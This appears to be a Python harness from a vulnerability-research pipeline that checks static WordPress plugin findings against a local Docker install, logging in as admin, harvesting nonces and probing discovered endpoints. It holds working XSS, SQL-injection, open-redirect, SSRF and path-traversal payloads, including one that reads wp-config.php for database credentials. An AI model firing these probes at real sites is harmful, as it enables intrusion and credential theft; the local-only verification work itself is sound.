"""Engine 3 dynamic verification harness — LOCAL DOCKER TARGET ONLY.

Given a static candidate, this attempts to actually reach the vulnerable code
path on the running local WordPress and observe exploit behavior, then records
an honest verdict:
  confirmed      : a probe proved the issue (marker reflected / SSRF callback hit / SQL error / file read)
  not_confirmed  : reachable endpoint(s) tried, no exploit signal (-> leans false positive)
  unreached      : could not derive/trigger an entry point (inconclusive)

It authenticates as the local admin (throwaway creds), harvests nonces from
plugin pages, discovers entry points (wp_ajax / admin-post / REST / admin
pages) from the plugin source, and shotguns marker payloads. This is heuristic:
a 'not_confirmed' is evidence toward FP, not proof of safety.
"""
from __future__ import annotations

import re
import socket
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
import http.cookiejar
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

from . import config

# ------------------------------------------------------------------ safety
def assert_local(url: str) -> None:
    host = urllib.parse.urlparse(url).hostname or ""
    if host not in ("localhost", "127.0.0.1", "::1", "host.docker.internal"):
        raise ValueError(f"dynamic probes restricted to local target; refusing {host!r}")


XSS_MARKER = "rtx9z1svgonload"          # simple, unlikely-to-collide token
XSS_PAYLOAD = f"\"'><svg/onload=alert('{XSS_MARKER}')>"
SQL_PAYLOAD = "'\"`)"
SQL_ERRORS = ("error in your sql syntax", "sqlstate", "unclosed quotation",
              "quoted string not properly terminated", "mysqli", "mysql_")
REDIR_HOST = "rt-evil.example"


# ------------------------------------------------------------- WP session
class WPSession:
    def __init__(self, base_url: str = None, user: str = "admin",
                 pw: str = "research_admin_pw"):
        self.base = (base_url or config.TARGET_URL).rstrip("/")
        assert_local(self.base)
        self.user, self.pw = user, pw
        self.cj = http.cookiejar.CookieJar()
        self.op = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.cj))
        self.logged_in = False

    def login(self) -> bool:
        self.op.open(f"{self.base}/wp-login.php", timeout=15).read()
        data = urllib.parse.urlencode({
            "log": self.user, "pwd": self.pw, "wp-submit": "Log In",
            "redirect_to": f"{self.base}/wp-admin/", "testcookie": "1",
        }).encode()
        req = urllib.request.Request(
            f"{self.base}/wp-login.php", data=data,
            headers={"User-Agent": config.USER_AGENT,
                     "Referer": f"{self.base}/wp-login.php"})
        self.op.open(req, timeout=15).read()
        self.logged_in = any(c.name.startswith("wordpress_logged_in") for c in self.cj)
        return self.logged_in

    def get(self, url: str) -> tuple[int, str, dict]:
        try:
            resp = self.op.open(urllib.request.Request(
                url, headers={"User-Agent": config.USER_AGENT}), timeout=20)
            return resp.getcode(), resp.read().decode("utf-8", "replace"), dict(resp.headers)
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace"), dict(e.headers)
        except Exception as e:  # noqa: BLE001
            return 0, f"__error__:{e}", {}

    def post(self, url: str, data: dict, no_redirect: bool = False) -> tuple[int, str, dict]:
        body = urllib.parse.urlencode(data).encode()
        try:
            op = self.op
            if no_redirect:
                op = urllib.request.build_opener(
                    urllib.request.HTTPCookieProcessor(self.cj), _NoRedirect())
            resp = op.open(urllib.request.Request(
                url, data=body, headers={"User-Agent": config.USER_AGENT}), timeout=20)
            return resp.getcode(), resp.read().decode("utf-8", "replace"), dict(resp.headers)
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace"), dict(e.headers)
        except Exception as e:  # noqa: BLE001
            return 0, f"__error__:{e}", {}

    _NONCE_RE = re.compile(r'(?:_wpnonce|nonce|_ajax_nonce|security)["\']?\s*[:=]\s*["\']([a-f0-9]{8,12})["\']')
    _HIDDEN_RE = re.compile(r'name=["\'](?:_wpnonce|_ajax_nonce|security)["\']\s+value=["\']([a-f0-9]{8,12})["\']')

    def harvest_nonces(self, html: str) -> list[str]:
        out = set(self._NONCE_RE.findall(html)) | set(self._HIDDEN_RE.findall(html))
        return list(out)


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


# --------------------------------------------------- entry-point discovery
_AJAX_RE = re.compile(r"wp_ajax_(?:nopriv_)?([a-zA-Z0-9_\-]+)")
_ADMINPOST_RE = re.compile(r"admin_post_(?:nopriv_)?([a-zA-Z0-9_\-]+)")
_REST_RE = re.compile(r"register_rest_route\(\s*['\"]([^'\"]+)['\"]\s*,\s*['\"]([^'\"]+)['\"]")
_PAGE_RE = re.compile(r"add_(?:menu|submenu|options|management|theme)_page\([^;]*?['\"]([a-zA-Z0-9_\-]+)['\"]\s*\)")
_PARAM_RE = re.compile(r"\$_(?:GET|POST|REQUEST|COOKIE)\s*\[\s*['\"]([a-zA-Z0-9_\-]+)['\"]")


def discover(plugin_root: Path) -> dict:
    ajax, adminpost, rest, pages = set(), set(), set(), set()
    for php in plugin_root.rglob("*.php"):
        try:
            t = php.read_text(encoding="utf-8", errors="replace")
        except Exception:
            continue
        ajax |= set(_AJAX_RE.findall(t))
        adminpost |= set(_ADMINPOST_RE.findall(t))
        rest |= {f"{a}/{b}".replace("//", "/") for a, b in _REST_RE.findall(t)}
        pages |= set(_PAGE_RE.findall(t))
    return {"ajax": sorted(ajax), "admin_post": sorted(adminpost),
            "rest": sorted(rest), "pages": sorted(pages)}


def params_in_file(path: Path) -> list[str]:
    try:
        t = path.read_text(encoding="utf-8", errors="replace")
    except Exception:
        return []
    return sorted(set(_PARAM_RE.findall(t)))


# ------------------------------------------------------------- SSRF listener
class _CallbackHandler(BaseHTTPRequestHandler):
    hits: set = set()

    def do_GET(self):  # noqa: N802
        _CallbackHandler.hits.add(self.path)
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"ok")

    def log_message(self, *a):  # silence
        return


class SSRFListener:
    def __init__(self):
        self.port = self._free_port()
        self.httpd = HTTPServer(("0.0.0.0", self.port), _CallbackHandler)
        _CallbackHandler.hits = set()
        self.token = f"rtssrf{int(time.time())}"

    @staticmethod
    def _free_port() -> int:
        s = socket.socket()
        s.bind(("", 0))
        p = s.getsockname()[1]
        s.close()
        return p

    @property
    def callback_url(self) -> str:
        # WP container reaches the host via host.docker.internal
        return f"http://host.docker.internal:{self.port}/{self.token}"

    def __enter__(self):
        self.t = threading.Thread(target=self.httpd.serve_forever, daemon=True)
        self.t.start()
        return self

    def hit(self) -> bool:
        return any(self.token in p for p in _CallbackHandler.hits)

    def __exit__(self, *a):
        self.httpd.shutdown()


# ------------------------------------------------------------------ probes
GENERIC_PARAMS = ["id", "name", "url", "file", "path", "redirect", "redirect_to",
                  "s", "q", "search", "page", "tab", "action", "data", "email"]


def _endpoints(base: str, disc: dict, params_hint: list[str]) -> list[dict]:
    eps: list[dict] = []
    for a in disc["ajax"]:
        eps.append({"url": f"{base}/wp-admin/admin-ajax.php", "method": "POST",
                    "fixed": {"action": a}, "label": f"ajax:{a}"})
    for a in disc["admin_post"]:
        eps.append({"url": f"{base}/wp-admin/admin-post.php", "method": "POST",
                    "fixed": {"action": a}, "label": f"admin-post:{a}"})
    for r in disc["rest"]:
        eps.append({"url": f"{base}/wp-json/{r.lstrip('/')}", "method": "GET",
                    "fixed": {}, "label": f"rest:{r}"})
    for p in disc["pages"]:
        eps.append({"url": f"{base}/wp-admin/admin.php?page={p}", "method": "GET",
                    "fixed": {}, "label": f"page:{p}"})
    return eps


def _inject(session: WPSession, ep: dict, param: str, value: str,
            nonces: list[str], no_redirect: bool = False):
    data = dict(ep["fixed"])
    data[param] = value
    for nk in ("_wpnonce", "_ajax_nonce", "security", "nonce"):
        if nonces:
            data[nk] = nonces[0]
    if ep["method"] == "GET":
        sep = "&" if "?" in ep["url"] else "?"
        url = ep["url"] + sep + urllib.parse.urlencode(data)
        return session.get(url)
    return session.post(ep["url"], data, no_redirect=no_redirect)


def verify_finding(session: WPSession, finding: dict, plugin_root: Path,
                   disc: dict, nonces: list[str]) -> dict:
    vclass = finding.get("vuln_class", "")
    fpath = plugin_root / finding.get("file", "")
    params = params_in_file(fpath) or GENERIC_PARAMS
    eps = _endpoints(session.base, disc, params)
    result = {"method": f"dynamic_{vclass}", "confirmed": False, "verdict": "unreached",
              "endpoint": "", "param": "", "evidence": "", "tried": 0}
    if not eps:
        result["evidence"] = "no entry points discovered for this plugin"
        return result

    # SSRF needs a live callback listener wrapping the whole attempt
    if vclass == "ssrf":
        return _verify_ssrf(session, eps, params, nonces, result)

    for ep in eps[:40]:                      # cap to keep runs bounded
        for param in params[:12]:
            result["tried"] += 1
            ok, ev = _probe(session, ep, param, vclass, nonces)
            if ok:
                result.update(confirmed=True, verdict="confirmed",
                              endpoint=ep["label"], param=param, evidence=ev)
                return result
    result["verdict"] = "not_confirmed"
    result["evidence"] = f"tried {result['tried']} endpoint/param combos, no exploit signal"
    return result


def _probe(session: WPSession, ep: dict, param: str, vclass: str,
           nonces: list[str]) -> tuple[bool, str]:
    if vclass == "xss":
        _, body, _ = _inject(session, ep, param, XSS_PAYLOAD, nonces)
        needle = f"svg/onload=alert('{XSS_MARKER}')"
        if needle in body:
            return True, "unescaped XSS payload reflected verbatim"
    elif vclass == "sqli":
        _, body, _ = _inject(session, ep, param, SQL_PAYLOAD, nonces)
        low = body.lower()
        for sig in SQL_ERRORS:
            if sig in low:
                return True, f"SQL error signature: {sig!r}"
    elif vclass in ("open_redirect", "header_injection"):
        _, _, hdrs = _inject(session, ep, param, f"http://{REDIR_HOST}/", nonces,
                             no_redirect=True)
        loc = hdrs.get("Location", "") or hdrs.get("location", "")
        if REDIR_HOST in loc:
            return True, f"Location header -> {loc}"
    elif vclass in ("lfi", "path_traversal"):
        payload = "../../../../../../var/www/html/wp-config.php"
        _, body, _ = _inject(session, ep, param, payload, nonces)
        if "DB_NAME" in body or "DB_PASSWORD" in body:
            return True, "wp-config.php contents disclosed"
    else:
        _, body, _ = _inject(session, ep, param, XSS_MARKER, nonces)
        if XSS_MARKER in body:
            return True, "input reflected in response (generic)"
    return False, ""


def _verify_ssrf(session, eps, params, nonces, result) -> dict:
    with SSRFListener() as lst:
        for ep in eps[:40]:
            for param in params[:12]:
                result["tried"] += 1
                _inject(session, ep, param, lst.callback_url, nonces)
                time.sleep(0.05)
                if lst.hit():
                    result.update(confirmed=True, verdict="confirmed",
                                  endpoint=ep["label"], param=param,
                                  evidence=f"server-side request reached local listener ({lst.callback_url})")
                    return result
        # give late callbacks a moment
        time.sleep(1.0)
        if lst.hit():
            result.update(confirmed=True, verdict="confirmed",
                          evidence="delayed SSRF callback received")
            return result
    result["verdict"] = "not_confirmed"
    result["evidence"] = f"tried {result['tried']} combos, no SSRF callback received"
    return result
